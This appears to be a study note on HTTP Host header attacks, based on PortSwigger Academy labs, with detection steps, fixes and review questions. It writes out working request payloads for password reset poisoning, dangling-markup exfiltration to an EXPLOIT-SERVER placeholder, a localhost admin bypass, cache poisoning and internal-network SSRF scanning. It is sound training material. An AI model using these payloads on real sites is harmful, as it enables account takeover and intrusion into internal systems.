# HTTP Host header attacks

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *HTTP Host header attacks*

Placeholders: `TARGET` is the vulnerable site, `EXPLOIT-SERVER` is a server you control and `COLLABORATOR` is your Burp Collaborator domain.

## Description

The `Host` header says which site the client wants to visit. Servers use it because one IP address can host several sites, or because a proxy distributes requests to several internal servers.

The problem is that **the client controls it**. If the application or proxy trusts it, it can cause several attacks:

| Use of `Host` | Attack |
| --- | --- |
| Generating links in emails | Password reset poisoning |
| Generating URLs in the page | Web cache poisoning |
| Deciding whether the user is internal | Access control bypass |
| Deciding where the proxy sends the request | Routing-based SSRF |
| Inserting it in a query | SQL injection and other server-side faults |

Many times the fault is not in the code but in the configuration, because other headers such as `X-Forwarded-Host` are accepted by default.

## How to detect it

In Repeater, the destination of the connection and `Host` are independent, so you can change the header without losing the server.

1. **Arbitrary domain.** `Host: example.com`. If the site still responds, look for where that value appears.
2. **If it is blocked, check the validation:**

```text
Host: TARGET:test
Host: notTARGET
Host: compromised-subdomain.TARGET
```

3. **Ambiguous requests**, so that the proxy and the application read different values:

```http
GET / HTTP/1.1
Host: TARGET
Host: example.com
```

```http
GET https://TARGET/ HTTP/1.1
Host: example.com
```

```http
GET / HTTP/1.1
    Host: example.com
Host: TARGET
```

4. **Alternative headers:**

```text
X-Forwarded-Host   X-Host   X-Forwarded-Server   X-HTTP-Host-Override   Forwarded
```

5. **Collaborator in `Host`**, to detect routing-based SSRF.
6. Repeat the test as the **second request of the same connection**.

| Observation | Possible attack |
| --- | --- |
| Your domain appears in an email | Password reset poisoning |
| Your domain appears in a page with cache | Web cache poisoning |
| Collaborator receives HTTP | Routing-based SSRF |
| Message "only local users" | Try `Host: localhost` |
| Timeout instead of "Invalid host" | The proxy tries to connect to your host |

## How to fix or prevent it

1. Do not use `Host` in the code. Use relative URLs.
2. If you need absolute URLs, take the domain from the **configuration**.
3. Validate `Host` against an allowlist (`ALLOWED_HOSTS` in Django).
4. Disable `X-Forwarded-Host` and similar headers if they are not needed.
5. In the proxy, only forward to permitted domains.
6. Do not host internal sites on the same server as public ones.
7. Validate every request, not only the first of each connection.

Vulnerable:

```python
link = f"https://{request.headers['Host']}/reset?token={token}"
```

Fixed:

```python
link = f"{settings.PUBLIC_BASE_URL}/reset?token={token}"
```

In Nginx, reject unknown domains (not from the Academy):

```nginx
server {
    listen 80 default_server;
    listen 443 ssl default_server;
    server_name _;
    ssl_reject_handshake on;
    return 444;
}
```

## Techniques and payloads

### 1. Password reset poisoning

**When:** the email contains a link with a token.

**Identify:** ask for the reset of **your** account with another domain, and look at the email link.

```http
POST /forgot-password HTTP/1.1
Host: EXPLOIT-SERVER
Content-Type: application/x-www-form-urlencoded

username=YOUR-USER
```

When the link is opened, the token appears in your server's log. An antivirus that analyses links can also open it.

Lab: Basic password reset poisoning (Apprentice)

### 2. Email HTML injection with the port

**When:** the domain is validated, but the port is not, and the email is HTML.

**Identify:** `Host: TARGET:test` is accepted and appears in the email.

**Idea:** the port closes the attribute and opens a link that is not closed. Everything that comes after, such as the new password, becomes part of the URL (dangling markup):

```text
Host: TARGET:'<a href="//EXPLOIT-SERVER/?
```

The quote must match the email's HTML: view the raw message.

Lab: Password reset poisoning via dangling markup (Expert)

### 3. Access as a local user

**When:** the error says that the panel is only for local users.

```http
GET /admin HTTP/1.1
Host: localhost
```

Lab: Host header authentication bypass (Apprentice)

### 4. Cache poisoning with two Host headers

**When:** changing `Host` blocks the request, but a second one is ignored by the proxy and used by the application.

**Identify:** the second value appears in the URL of a script. Repeat without it: the cached response keeps it.

```http
GET /?cb=1234 HTTP/1.1
Host: TARGET
Host: EXPLOIT-SERVER
```

Lab: Web cache poisoning via ambiguous requests (Practitioner)

### 5. Routing-based SSRF

**When:** the proxy decides the destination with `Host`.

**Identify:** with `Host: COLLABORATOR`, you receive an HTTP request.

Then search the internal network with Intruder, **turning off "Update Host header to match target"**:

```http
GET / HTTP/1.1
Host: 192.168.0.§0§
```

Payload: numbers from 0 to 255. Look for a different status code.

Lab: Routing-based SSRF (Practitioner)

### 6. SSRF with an absolute URL

**When:** a changed `Host` is blocked, but the full URL is accepted in the request line.

**Identify:** when you send both, the error changes from "blocked" to a timeout: only the URL is validated.

```http
GET https://TARGET/ HTTP/1.1
Host: COLLABORATOR
```

Lab: SSRF via flawed request parsing (Practitioner)

### 7. Connection state

**When:** the server validates `Host` only in the first request of each connection.

In Repeater, make a group with two tabs and use **"Send group in sequence (single connection)"**:

```http
GET / HTTP/1.1
Host: TARGET
Connection: keep-alive
```

```http
GET /admin HTTP/1.1
Host: 192.168.0.1
```

**Identify:** the second request alone is redirected, but in the group it shows something else.

Lab: Host validation bypass via connection state attack (Practitioner)

### 8. Without a dedicated lab

**Virtual hosts:** find internal sites on the same IP.

```bash
ffuf -u https://TARGET/ -H "Host: FUZZ.example.com" -w subdomains.txt -ac
```

**Request line with `@`:** if the proxy joins `http://backend` with the path, this connects to another host:

```http
GET @private-intranet/example HTTP/1.1
```

**Classic vulnerabilities:** try `Host: TARGET'` and look for SQL errors.

## Beyond the Academy

Additions that do not come from the Academy.

### Other emails that use the domain

Reset is not the only one: invitations, account verification, login links ("magic links"), email change and exported files.

### SNI different from Host

Some CDNs route by the TLS name (SNI) and others by `Host`. To send a different one:

```bash
curl -sk --resolve public.example.com:443:IP https://public.example.com/ -H 'Host: internal.example.com'
```

### Alternatives to localhost

```text
127.0.0.1    localhost:80    [::1]    0.0.0.0    localhost.
```

### HTTP/2

There, `:authority` replaces `Host`. Try sending both with different values from the Inspector.

### OAuth and SAML

If the application builds `redirect_uri` or its callback address with `Host`, the code can end up on another domain.

### Avoiding false positives

- A redirect to your domain by changing `Host` has no impact by itself: you cannot make the victim's browser send it. You need a cache, an email or another component.
- For reset poisoning, prove it with **the email you received**, on your own account.
- A DNS lookup in Collaborator without HTTP is not enough to state that there is SSRF.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>A page reflects the <code>Host</code> header. Why is that not enough for a finding?</summary>

A normal browser sets `Host` from the URL, so an attacker cannot change it in the victim's request. It needs a second component: a cache that stores the response, an email with the generated link, or a proxy that routes with that value.

</details>

<details>
<summary>The application validates <code>Host</code>. Why test <code>X-Forwarded-Host</code> as well?</summary>

Many frameworks use it to build URLs when they are behind a proxy, and may give it priority. If the proxy does not remove the client's value, the validated header is not the one that matters.

</details>

<details>
<summary>What does an absolute URL in the request line test?</summary>

Whether two components choose the host from different places. The specification says that the host of an absolute URL takes priority over `Host`. If the front-end validates one and the application or the router uses the other, the validation is avoided.

</details>

<details>
<summary>Why must each request on a connection be validated?</summary>

Some front ends check the host only in the first request and assume that the rest go to the same site. A valid request followed by one with an internal host, over the same connection, then reaches the internal system.

</details>

## References

- [Cracking the lens: targeting HTTP's hidden attack-surface](https://portswigger.net/research/cracking-the-lens-targeting-https-hidden-attack-surface)
- [Browser-Powered Desync Attacks: A New Frontier in HTTP Request Smuggling](https://portswigger.net/research/browser-powered-desync-attacks)
